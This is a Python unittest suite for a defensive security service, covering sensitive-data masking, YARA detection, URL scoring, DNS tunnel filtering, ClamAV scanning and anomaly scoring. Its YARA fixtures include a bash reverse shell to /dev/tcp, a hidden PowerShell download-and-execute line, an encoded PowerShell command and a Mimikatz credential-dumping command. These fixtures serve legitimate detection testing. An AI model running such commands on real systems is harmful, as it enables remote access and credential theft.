from __future__ import annotations

import json
import os
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from unittest.mock import patch
from urllib.error import HTTPError
from urllib.request import ProxyHandler, Request, build_opener

LOCAL_OPENER = build_opener(ProxyHandler({}))

ROOT = Path(__file__).resolve().parent
os.environ.setdefault("YARA_RULES_DIR", str(ROOT / "rules"))
os.environ.setdefault("THREAT_FEED_FILE", str(ROOT / "threat-hosts.txt"))
os.environ.setdefault("GLYPH_INTERNAL_TOKEN", "test-token")

import server


class SecurityFunctionsTests(unittest.TestCase):
    def test_card_detection_masks_without_returning_raw_value(self) -> None:
        raw = "4111-1111-1111-1111"
        detections = server.detect_sensitive_values(f"payment {raw}")
        self.assertEqual(len(detections), 1)
        self.assertEqual(detections[0]["type"], "payment_card")
        self.assertNotIn(raw, json.dumps(detections))
        self.assertEqual(detections[0]["masked"], "************1111")

    def test_rejects_invalid_card_checksum(self) -> None:
        self.assertEqual(server.detect_sensitive_values("4111 1111 1111 1112"), [])

    def test_detects_verhoeff_valid_aadhaar_like_id_and_rejects_invalid_checksum(self) -> None:
        valid_id = "2345 6789 0124"
        invalid_id = "2345 6789 0123"
        detections = server.detect_sensitive_values(f"ID {valid_id} bad {invalid_id} key sk-1234567890abcdef")
        types = {detection["type"] for detection in detections}
        self.assertEqual(types, {"national_id_like", "api_key"})
        self.assertEqual(len(detections), 2)
        self.assertNotIn(valid_id, json.dumps(detections))
        self.assertNotIn("sk-1234567890abcdef", json.dumps(detections))

    def test_yara_rules_detect_fixtures(self) -> None:
        powershell = b"powershell -WindowStyle Hidden DownloadString(url); IEX(script)"
        self.assertIn("Suspicious_PowerShell_Downloader", server.yara_matches(powershell))
        self.assertIn("Credential_Dumping_Indicators", server.yara_matches(b"sekurlsa::logonpasswords"))
        self.assertIn("Suspicious_Encoded_PowerShell", server.yara_matches(b"powershell -WindowStyle Hidden -EncodedCommand AAA="))
        self.assertIn("Suspicious_Reverse_Shell", server.yara_matches(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"))
        self.assertEqual(server.yara_matches(b"ordinary safe content"), [])

    def test_url_scoring_explains_suspicious_signals(self) -> None:
        result = server.score_url("http://192.0.2.10/login")
        self.assertEqual(result["label"], "suspicious")
        features = {item["feature"] for item in result["reasons"]}
        self.assertIn("ipv4_literal_host", features)
        self.assertIn("unencrypted_http", features)

    def test_dns_detects_long_high_entropy_label(self) -> None:
        reason = server.DNSFilter.suspicious_name("a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6.example")
        self.assertEqual(reason, "high_entropy_dns_label")

    def test_dns_rejects_tunnel_label_and_forwards_safe_queries(self) -> None:
        from dnslib import A, QTYPE, RR, DNSRecord

        class CapturingSocket:
            def __init__(self) -> None:
                self.payload = b""

            def sendto(self, payload: bytes, _address: tuple[str, int]) -> None:
                self.payload = payload

        tunnel_packet = DNSRecord.question(
            "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6.example", "A"
        ).pack()
        captured = CapturingSocket()
        with patch("server.emit_event") as publish_event:
            server.DNSFilter().handle(tunnel_packet, ("127.0.0.1", 12345), captured)
        publish_event.assert_called_once()
        event_payload = publish_event.call_args[0][0]
        self.assertTrue(str(event_payload["timestamp"]).endswith("Z"))
        self.assertEqual(DNSRecord.parse(captured.payload).header.rcode, 5)

        upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        upstream.bind(("127.0.0.1", 0))
        upstream.settimeout(2)

        def answer_query() -> None:
            packet, address = upstream.recvfrom(2048)
            question = DNSRecord.parse(packet)
            response = question.reply()
            response.add_answer(RR(question.q.qname, QTYPE.A, rdata=A("192.0.2.44")))
            upstream.sendto(response.pack(), address)

        worker = threading.Thread(target=answer_query, daemon=True)
        worker.start()
        try:
            safe_query = DNSRecord.question("www.example.com", "A").pack()
            captured = CapturingSocket()
            resolver = server.DNSFilter("127.0.0.1", upstream.getsockname()[1])
            resolver.handle(safe_query, ("127.0.0.1", 12345), captured)
            answer = DNSRecord.parse(captured.payload)
            self.assertEqual(answer.header.rcode, 0)
            self.assertEqual(str(answer.rr[0].rdata), "192.0.2.44")
        finally:
            upstream.close()
            worker.join(timeout=2)

    def test_clamav_disabled_by_default_and_parses_found_signature(self) -> None:
        original_enabled = server.CLAMAV_ENABLED
        server.CLAMAV_ENABLED = False
        try:
            self.assertEqual(server.clamav_scan(b"anything"), ("disabled", None))
        finally:
            server.CLAMAV_ENABLED = original_enabled
        self.assertEqual(
            server.parse_clamav_response("stream: Win.Test.Sample-1 FOUND\0"),
            ("infected", "Win.Test.Sample-1"),
        )
        self.assertEqual(server.parse_clamav_response("stream: OK\0"), ("clean", None))

    def test_clamav_stream_protocol_reports_clean_and_infected_payload(self) -> None:
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.bind(("127.0.0.1", 0))
        listener.listen(1)
        port = listener.getsockname()[1]
        original_host, original_port, original_enabled = (
            server.CLAMD_HOST,
            server.CLAMD_PORT,
            server.CLAMAV_ENABLED,
        )
        server.CLAMD_HOST, server.CLAMD_PORT, server.CLAMAV_ENABLED = "127.0.0.1", port, True

        def serve() -> None:
            connection, _ = listener.accept()
            with connection:
                self.assertEqual(connection.recv(64), b"zINSTREAM\0")
                while True:
                    size = struct.unpack("!I", connection.recv(4))[0]
                    if size == 0:
                        break
                    chunk = bytearray()
                    while len(chunk) < size:
                        chunk.extend(connection.recv(size - len(chunk)))
                    self.assertEqual(bytes(chunk), b"malware fixture")
                connection.sendall(b"stream: Win.Test.Sample-1 FOUND\0")

        worker = threading.Thread(target=serve, daemon=True)
        worker.start()
        try:
            self.assertEqual(server.clamav_scan(b"malware fixture"), ("infected", "Win.Test.Sample-1"))
        finally:
            server.CLAMD_HOST, server.CLAMD_PORT, server.CLAMAV_ENABLED = (
                original_host,
                original_port,
                original_enabled,
            )
            listener.close()
            worker.join(timeout=2)

    def test_threat_feed_refresh_preserves_seed_hosts(self) -> None:
        class FakeResponse:
            def __enter__(self):
                return self

            def __exit__(self, *_args):
                return False

            def read(self, _limit: int) -> bytes:
                return b"0.0.0.0 newly-listed.example.test\n"

        with tempfile.TemporaryDirectory() as tmp:
            original_file, original_seed = server.FEED_FILE, server.THREAT_FEED_SEED
            server.THREAT_FEED_SEED = ROOT / "threat-hosts.txt"
            server.FEED_FILE = Path(tmp) / "threat-hosts.txt"
            try:
                server.load_feed()
                with patch("server.urlopen", return_value=FakeResponse()):
                    server.refresh_feed()
                self.assertTrue(server.is_threat_host("phishing.example.test"))
                self.assertTrue(server.is_threat_host("newly-listed.example.test"))
                self.assertTrue(server.is_threat_host("sub.phishing.example.test"))
                self.assertFalse(server.is_threat_host("safe.example.test"))
            finally:
                server.FEED_FILE, server.THREAT_FEED_SEED = original_file, original_seed

    def test_behavior_model_persists_and_flags_outlier(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            original_file = server.BEHAVIOR_STATE_FILE
            server.BEHAVIOR_STATE_FILE = Path(tmp) / "behavior.json"
            try:
                user = "unit-test-persist"
                for _ in range(6):
                    baseline = server.score_behavior(
                        user,
                        {"requests_per_minute": 2, "unique_domains": 2, "denied_rate": 0.0, "alerts_per_hour": 0},
                    )
                self.assertFalse(baseline["anomaly"])
                server.OBSERVATIONS.clear()
                server.load_behavior_state()
                result = server.score_behavior(
                    user,
                    {"requests_per_minute": 100, "unique_domains": 80, "denied_rate": 1.0, "alerts_per_hour": 10},
                )
                self.assertTrue(result["anomaly"])
                self.assertTrue(result["reasons"])
            finally:
                server.BEHAVIOR_STATE_FILE = original_file


class SecurityHTTPTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.received_events: list[dict[str, object]] = []

        class CollectorHandler(BaseHTTPRequestHandler):
            def log_message(self, *_args):
                return

            def do_POST(self):
                length = int(self.headers.get("Content-Length", "0"))
                cls.received_events.append(json.loads(self.rfile.read(length)))
                self.send_response(202)
                self.end_headers()

        cls.collector = HTTPServer(("127.0.0.1", 0), CollectorHandler)
        cls.collector_thread = threading.Thread(target=cls.collector.serve_forever, daemon=True)
        cls.collector_thread.start()
        collector_url = f"http://127.0.0.1:{cls.collector.server_address[1]}/internal/events"

        cls.tmpdir = tempfile.TemporaryDirectory()
        cls.process = subprocess.Popen(
            [sys.executable, str(ROOT / "server.py")],
            env={
                **os.environ,
                "SECURITY_LISTEN_ADDR": "127.0.0.1",
                "SECURITY_PORT": "18090",
                "DNS_ENABLED": "false",
                "CLAMAV_ENABLED": "false",
                "EVENTS_URL": collector_url,
                "BEHAVIOR_STATE_FILE": str(Path(cls.tmpdir.name) / "behavior.json"),
                "THREAT_FEED_FILE": str(Path(cls.tmpdir.name) / "threat-hosts.txt"),
                "THREAT_FEED_SEED": str(ROOT / "threat-hosts.txt"),
                "YARA_RULES_DIR": str(ROOT / "rules"),
                "NO_PROXY": "127.0.0.1,localhost",
                "no_proxy": "127.0.0.1,localhost",
            },
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        cls.base = "http://127.0.0.1:18090"
        for _ in range(100):
            if cls.process.poll() is not None:
                out, err = cls.process.communicate()
                raise RuntimeError(f"Security server exited during startup: {err or out}")
            try:
                with LOCAL_OPENER.open(cls.base + "/health", timeout=1):
                    break
            except OSError:
                time.sleep(0.1)
        else:
            cls.process.terminate()
            out, err = cls.process.communicate(timeout=5)
            raise RuntimeError(f"Security server failed to become ready: {err or out}")

    @classmethod
    def tearDownClass(cls) -> None:
        cls.process.terminate()
        try:
            cls.process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            cls.process.kill()
            cls.process.wait(timeout=5)
        cls.collector.shutdown()
        cls.collector.server_close()
        cls.tmpdir.cleanup()

    def post(self, path: str, body: dict[str, object], token: str = "test-token"):
        request = Request(
            self.base + path,
            data=json.dumps(body).encode(),
            headers={"Content-Type": "application/json", "Authorization": f"Bearer {token}"},
            method="POST",
        )
        try:
            return json.loads(LOCAL_OPENER.open(request, timeout=3).read())
        except HTTPError as error:
            return json.loads(error.read())

    def test_http_scan_emits_masked_iso_event_without_raw_match(self) -> None:
        self.__class__.received_events.clear()
        raw = "4111111111111111"
        result = self.post("/scan", {"text": f"card={raw}"})
        self.assertTrue(result["blocked"])
        self.assertEqual(result["clamav"], "disabled")
        self.assertNotIn(raw, json.dumps(result))
        self.assertEqual(result["dlp"][0]["type"], "payment_card")
        self.assertEqual(len(self.__class__.received_events), 1)
        emitted = self.__class__.received_events[0]
        self.assertNotIn(raw, json.dumps(emitted))
        self.assertIsInstance(emitted["timestamp"], str)
        self.assertTrue(str(emitted["timestamp"]).endswith("Z"))

    def test_http_url_score_exposes_reasons(self) -> None:
        result = self.post("/score", {"url": "http://192.0.2.10/login"})
        self.assertEqual(result["label"], "suspicious")
        self.assertTrue(result["reasons"])

    def test_http_metrics_exposes_security_counters(self) -> None:
        metrics = LOCAL_OPENER.open(self.base + "/metrics", timeout=2).read().decode("ascii")
        self.assertIn("glyph_security_feed_hosts", metrics)
        self.assertIn("glyph_security_scans_total", metrics)
        self.assertIn("glyph_security_dns_queries_total", metrics)

    def test_http_requires_internal_token(self) -> None:
        result = self.post("/scan", {"text": "safe"}, token="wrong")
        self.assertEqual(result["error"], "unauthorized")


if __name__ == "__main__":
    unittest.main()
